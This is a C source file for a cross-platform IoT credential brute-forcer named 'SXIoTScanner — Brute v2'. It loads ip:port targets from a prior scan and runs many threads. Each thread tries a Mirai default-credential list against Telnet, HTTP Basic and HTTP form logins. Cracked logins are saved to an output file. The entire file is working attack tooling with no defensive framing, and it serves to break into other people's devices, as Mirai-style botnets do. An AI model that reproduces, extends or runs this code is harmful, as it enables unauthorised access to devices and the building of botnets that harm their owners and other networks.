#ifdef SXI_WINDOWS
#   include <fcntl.h>
#else
#   include <fcntl.h>
#endif

#include "platform.h"
#include "creds.h"
#include "telnet.h"
#include "http.h"
#include "netutil.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct target_node {
    char                ip[64];
    uint16_t            port;
    struct target_node *next;
} target_node_t;

typedef struct {
    target_node_t *head;
    target_node_t *tail;
    int            count;
} target_queue_t;

static target_queue_t  g_queue;
static sxi_mutex_t     g_q_lock;
static sxi_mutex_t     g_out_lock;
static sxi_atomic_t g_done;
static sxi_atomic_t g_hits;
static int             g_total;
static FILE           *g_outf;
static uint64_t        g_timeout_ms;

static void queue_push(target_queue_t *q,
                       const char *ip, uint16_t port)
{
    target_node_t *n = (target_node_t *)malloc(sizeof(target_node_t));
    if (!n) return;
    strncpy(n->ip, ip, sizeof(n->ip) - 1);
    n->ip[sizeof(n->ip)-1] = '\0';
    n->port = port;
    n->next = NULL;
    if (!q->head) { q->head = q->tail = n; }
    else          { q->tail->next = n; q->tail = n; }
    q->count++;
}

static int queue_pop(target_queue_t *q, char *ip_out, uint16_t *port_out)
{
    target_node_t *n;
    if (!q->head) return 0;
    n = q->head;
    strncpy(ip_out, n->ip, 64);
    *port_out = n->port;
    q->head = n->next;
    if (!q->head) q->tail = NULL;
    free(n);
    q->count--;
    return 1;
}

static void load_targets(const char *path, target_queue_t *q)
{
    FILE *f = fopen(path, "r");
    char  line[256];

    if (!f) {
        fprintf(stderr, "[!] Cannot open input: %s\n", path);
        exit(1);
    }

    while (fgets(line, sizeof(line), f)) {
        char    *sep;
        uint16_t port;
        int      plen;

        
        plen = (int)strlen(line);
        while (plen > 0 && (line[plen-1]=='\n'||line[plen-1]=='\r'))
            line[--plen] = '\0';

        if (plen == 0) continue;

        
        sep = strrchr(line, ':');
        if (!sep) continue;

        *sep = '\0';
        port = (uint16_t)atoi(sep + 1);
        if (port == 0) continue;

        queue_push(q, line, port);
    }
    fclose(f);
}

typedef struct {
    int thread_id;
} worker_arg_t;

#ifdef SXI_WINDOWS
static DWORD WINAPI worker(LPVOID arg) {
#else
static void *worker(void *arg) {
#endif
    (void)arg;

    for (;;) {
        char     ip[64];
        uint16_t port;
        int      got;
        int      ci;
        auth_info_t auth;
        auth_type_t auth_type = AUTH_UNKNOWN;
        int      auth_probed  = 0;

        
        sxi_mutex_lock(&g_q_lock);
        got = queue_pop(&g_queue, ip, &port);
        sxi_mutex_unlock(&g_q_lock);

        if (!got) break;

        
        if (is_http_port(port)) {
            memset(&auth, 0, sizeof(auth));
            auth_type   = http_detect_auth(ip, port, g_timeout_ms, &auth);
            auth_probed = 1;
        }

        
        for (ci = 0; ci < MIRAI_CREDS_COUNT; ci++) {
            const char *user = MIRAI_CREDS[ci].user;
            const char *pass = MIRAI_CREDS[ci].pass;
            int         ok   = 0;

            if (is_telnet_port(port)) {
                ok = (telnet_try(ip, port, user, pass, g_timeout_ms)
                      == TELNET_SUCCESS);
            } else if (is_http_port(port)) {
                if (!auth_probed || auth_type == AUTH_UNKNOWN) {
                    
                    ok = (http_basic_try(ip, port, user, pass, g_timeout_ms)
                          == HTTP_SUCCESS);
                } else if (auth_type == AUTH_BASIC) {
                    ok = (http_basic_try(ip, port, user, pass, g_timeout_ms)
                          == HTTP_SUCCESS);
                } else if (auth_type == AUTH_FORM) {
                    ok = (http_form_try(ip, port, user, pass, &auth, g_timeout_ms)
                          == HTTP_SUCCESS);
                }
            } else {
                
                ok = (telnet_try(ip, port, user, pass, g_timeout_ms)
                      == TELNET_SUCCESS);
            }

            if (ok) {
                char line[256];
                int  llen;

                llen = snprintf(line, sizeof(line),
                                "%s:%u:%s:%s\n", ip, (unsigned)port, user, pass);

                printf("  [+] %s:%u  user=%-16s  pass=%s\n",
                       ip, (unsigned)port, user, pass);
                fflush(stdout);

                sxi_mutex_lock(&g_out_lock);
                fwrite(line, 1, (size_t)llen, g_outf);
                fflush(g_outf);
                sxi_mutex_unlock(&g_out_lock);

                sxi_atomic_add(&g_hits, 1);
                break; 
            }
        }

        {
            int done = sxi_atomic_add(&g_done, 1);
            if (done % 100 == 0) {
                printf("  [~] %d/%d  hits: %d\n",
                       done, g_total, sxi_atomic_load(&g_hits));
                fflush(stdout);
            }
        }
    }

#ifdef SXI_WINDOWS
    return 0;
#else
    return NULL;
#endif
}

static void print_banner(void)
{
    printf("╔══════════════════════════════════════════════════╗\n");
    printf("║   SXIoTScanner — Brute v2  (C / cross-platform) ║\n");
    printf("╚══════════════════════════════════════════════════╝\n");
}

static void print_usage(const char *argv0)
{
    printf("Usage: %s [OPTIONS]\n\n", argv0);
    printf("  --brt  <file>   Input file  (default: scanneds.txt)\n");
    printf("  -out   <file>   Output file (default: bruted.txt)\n");
    printf("  --workers <n>   Thread count (default: 50)\n");
    printf("  --timeout <ms>  Socket timeout in ms (default: 3000)\n\n");
    printf("Input format:  ip:port  (one per line)\n");
    printf("Output format: ip:port:user:pass\n\n");
    printf("Supported: Telnet (23,2323,7547,…) · HTTP Basic · HTTP Form\n\n");
}

int main(int argc, char *argv[])
{
    const char  *brt_file  = "scanneds.txt";
    const char  *out_file  = "bruted.txt";
    int          workers   = 50;
    int          i;

    sxi_thread_t  *threads;
    worker_arg_t  *wargs;

    
    g_timeout_ms = 3000;

    
    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--brt")     && i+1 < argc) brt_file    = argv[++i];
        else if (!strcmp(argv[i], "-out") && i+1 < argc) out_file    = argv[++i];
        else if (!strcmp(argv[i], "--workers") && i+1<argc) workers  = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--timeout") && i+1<argc) g_timeout_ms = (uint64_t)atoi(argv[++i]);
        else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            print_banner();
            print_usage(argv[0]);
            return 0;
        }
    }

    if (workers < 1)  workers = 1;
    if (workers > 500) workers = 500;

    
    if (sxi_net_init() < 0) {
        fprintf(stderr, "[!] Network init failed\n");
        return 1;
    }

    print_banner();
    printf("  Input   : %s\n", brt_file);
    printf("  Output  : %s\n", out_file);
    printf("  Workers : %d\n", workers);
    printf("  Timeout : %llums\n\n", (unsigned long long)g_timeout_ms);

    
    memset(&g_queue, 0, sizeof(g_queue));
    sxi_mutex_init(&g_q_lock);
    sxi_mutex_init(&g_out_lock);

    load_targets(brt_file, &g_queue);
    g_total = g_queue.count;

#ifdef SXI_WINDOWS
    g_done = 0;
    g_hits = 0;
#else
    atomic_init(&g_done, 0);
    atomic_init(&g_hits, 0);
#endif

    printf("  Targets  : %d\n", g_total);
    printf("  Cred sets: %d\n\n", MIRAI_CREDS_COUNT);

    if (g_total == 0) {
        fprintf(stderr, "[!] No targets loaded from %s\n", brt_file);
        return 1;
    }

    g_outf = fopen(out_file, "w");
    if (!g_outf) {
        fprintf(stderr, "[!] Cannot open output: %s\n", out_file);
        return 1;
    }

    
    threads = (sxi_thread_t  *)malloc(sizeof(sxi_thread_t)  * (size_t)workers);
    wargs   = (worker_arg_t  *)malloc(sizeof(worker_arg_t)  * (size_t)workers);

    if (!threads || !wargs) {
        fprintf(stderr, "[!] Out of memory\n");
        return 1;
    }

    for (i = 0; i < workers; i++) {
        wargs[i].thread_id = i;
        if (sxi_thread_create(&threads[i], worker, &wargs[i]) != 0) {
            fprintf(stderr, "[!] Thread %d create failed\n", i);
        }
    }

    
    for (i = 0; i < workers; i++)
        sxi_thread_join(threads[i]);

    fclose(g_outf);

    printf("\n  [✓] Done — %d/%d processed  —  hits: %d  —  %s\n",
           sxi_atomic_load(&g_done), g_total,
           sxi_atomic_load(&g_hits), out_file);

    free(threads);
    free(wargs);
    sxi_mutex_destroy(&g_q_lock);
    sxi_mutex_destroy(&g_out_lock);
    sxi_net_cleanup();

    return 0;
}
